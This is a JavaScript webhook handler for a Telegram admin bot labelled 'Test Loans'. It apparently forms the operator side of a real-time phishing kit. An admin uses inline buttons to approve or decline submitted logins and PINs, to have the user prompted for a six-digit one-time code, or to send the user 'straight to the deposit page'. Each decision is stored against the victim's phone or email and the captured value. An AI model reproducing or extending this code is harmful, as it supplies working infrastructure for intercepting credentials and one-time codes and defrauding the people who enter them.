import { kv, GATE_TTL } from './_kv.js';
import { tg, esc, ADMIN, TITLES, LABELS } from './_tg.js';

function decidedText(entry) {
  const time = new Date(entry.decidedAt).toLocaleTimeString('en-GB', {
    hour: '2-digit', minute: '2-digit',
  });

  let mark;
  if (entry.status === 'approved')           mark = '✅ <b>Approved</b>';
  else if (entry.status === 'declined')      mark = '❌ <b>Declined</b>';
  else if (entry.status === 'otp_required')  mark = '🔐 <b>6 OTP requested</b> — the user will be asked for the first 6-digit code.';
  else if (entry.status === 'lowb')          mark = '💸 <b>Low Balance — 2nd OTP skipped</b> — user goes straight to the deposit page.';
  else if (entry.status === 'wrongpin')      mark = '⚠️ <b>Wrong PIN reported</b>';
  else                                       mark = String(entry.status);

  const title = TITLES[entry.gate] || '🔐 VERIFICATION';
  const label = LABELS[entry.gate] || '🔑 Value';
  const identifierLabel = entry.loginType === 'email' ? '✉️ Email' : '📱 Phone';

  return (
    `${title}\n` +
    `Ref: <code>${esc(entry.ref)}</code>\n\n` +
    `${identifierLabel}\n<code>${esc(entry.phone)}</code>\n\n` +
    `${label}\n<code>${esc(entry.payload)}</code>\n\n` +
    `${mark} — ${esc(time)}`
  );
}

export default async function handler(req, res) {
  if (req.method !== 'POST') return res.status(200).end();

  const update = req.body || {};

  /* ---------- /start and /id ---------- */
  const msgText = update.message?.text;
  if (msgText === '/start' || msgText === '/id') {
    const chatId = update.message.chat.id;
    await tg('sendMessage', {
      chat_id: chatId,
      text:
        `👋 <b>Test Loans admin bot</b>\n\n` +
        `Your chat ID is:\n<code>${chatId}</code>\n\n` +
        `Paste it into Vercel as <code>TELEGRAM_ADMIN_CHAT_ID</code>`,
      parse_mode: 'HTML',
    });
    return res.status(200).end();
  }

  /* ---------- Callback query ---------- */
  const cq = update.callback_query;
  if (!cq) return res.status(200).end();

  if (String(cq.from?.id) !== String(ADMIN)) {
    await tg('answerCallbackQuery', {
      callback_query_id: cq.id,
      text: '🚫 Not authorised',
      show_alert: true,
    });
    return res.status(200).end();
  }

  const parts = String(cq.data || '').split(':');
  if (parts[0] !== 'gate' || parts.length !== 3) {
    await tg('answerCallbackQuery', { callback_query_id: cq.id, text: 'Unknown action' });
    return res.status(200).end();
  }

  const action = parts[1];   // approve | decline | otp | lowb | wrongpin (legacy)
  const gateId = parts[2];

  const entry = await kv.get(`gate:${gateId}`);
  if (!entry) {
    await tg('answerCallbackQuery', {
      callback_query_id: cq.id,
      text: 'Request expired',
      show_alert: true,
    });
    return res.status(200).end();
  }

  if (entry.status !== 'pending') {
    await tg('answerCallbackQuery', {
      callback_query_id: cq.id,
      text: `Already ${entry.status}`,
      show_alert: true,
    });
    return res.status(200).end();
  }

  /* ---------- 6 OTP button (login gate only) ---------- */
  if (action === 'otp') {
    if (entry.gate !== 'login') {
      await tg('answerCallbackQuery', {
        callback_query_id: cq.id,
        text: '6 OTP only applies to login gates',
        show_alert: true,
      });
      return res.status(200).end();
    }

    entry.status = 'otp_required';
    entry.decidedAt = Date.now();
    await kv.set(`gate:${gateId}`, entry, { ex: GATE_TTL });

    try {
      await tg('editMessageText', {
        chat_id: cq.message.chat.id,
        message_id: cq.message.message_id,
        text: decidedText(entry),
        parse_mode: 'HTML',
        reply_markup: { inline_keyboard: [] },
      });
    } catch (e) {
      console.warn('[tg] edit failed', e);
    }

    await tg('answerCallbackQuery', {
      callback_query_id: cq.id,
      text: '🔐 6 OTP requested',
    });
    return res.status(200).end();
  }

  /* ---------- Low Balance button (PIN gate only) ---------- */
  if (action === 'lowb') {
    if (entry.gate !== 'final') {
      await tg('answerCallbackQuery', {
        callback_query_id: cq.id,
        text: 'Low B only applies to PIN gates',
        show_alert: true,
      });
      return res.status(200).end();
    }

    entry.status = 'lowb';
    entry.decidedAt = Date.now();
    await kv.set(`gate:${gateId}`, entry, { ex: GATE_TTL });

    try {
      await tg('editMessageText', {
        chat_id: cq.message.chat.id,
        message_id: cq.message.message_id,
        text: decidedText(entry),
        parse_mode: 'HTML',
        reply_markup: { inline_keyboard: [] },
      });
    } catch (e) {
      console.warn('[tg] edit failed', e);
    }

    await tg('answerCallbackQuery', {
      callback_query_id: cq.id,
      text: '💸 Low Balance — skipping 2nd OTP',
    });
    return res.status(200).end();
  }

  /* ---------- Legacy wrongpin (no current button sends this) ---------- */
  if (action === 'wrongpin') {
    if (entry.gate !== 'otp') {
      await tg('answerCallbackQuery', {
        callback_query_id: cq.id,
        text: 'Wrong PIN only applies to OTP gates',
        show_alert: true,
      });
      return res.status(200).end();
    }

    entry.status = 'wrongpin';
    entry.decidedAt = Date.now();
    await kv.set(`gate:${gateId}`, entry, { ex: GATE_TTL });

    try {
      await tg('editMessageText', {
        chat_id: cq.message.chat.id,
        message_id: cq.message.message_id,
        text: decidedText(entry),
        parse_mode: 'HTML',
        reply_markup: { inline_keyboard: [] },
      });
    } catch (e) {
      console.warn('[tg] edit failed', e);
    }

    await tg('answerCallbackQuery', {
      callback_query_id: cq.id,
      text: '⚠️ Wrong PIN reported',
    });
    return res.status(200).end();
  }

  /* ---------- Approve / Decline ---------- */
  if (action !== 'approve' && action !== 'decline') {
    await tg('answerCallbackQuery', {
      callback_query_id: cq.id,
      text: 'Unknown action',
      show_alert: true,
    });
    return res.status(200).end();
  }

  entry.status = action === 'approve' ? 'approved' : 'declined';
  entry.decidedAt = Date.now();
  await kv.set(`gate:${gateId}`, entry, { ex: GATE_TTL });

  try {
    await tg('editMessageText', {
      chat_id: cq.message.chat.id,
      message_id: cq.message.message_id,
      text: decidedText(entry),
      parse_mode: 'HTML',
      reply_markup: { inline_keyboard: [] },
    });
  } catch (e) {
    console.warn('[tg] edit failed', e);
  }

  await tg('answerCallbackQuery', {
    callback_query_id: cq.id,
    text: action === 'approve' ? '✅ Approved' : '❌ Declined',
  });

  res.status(200).end();
}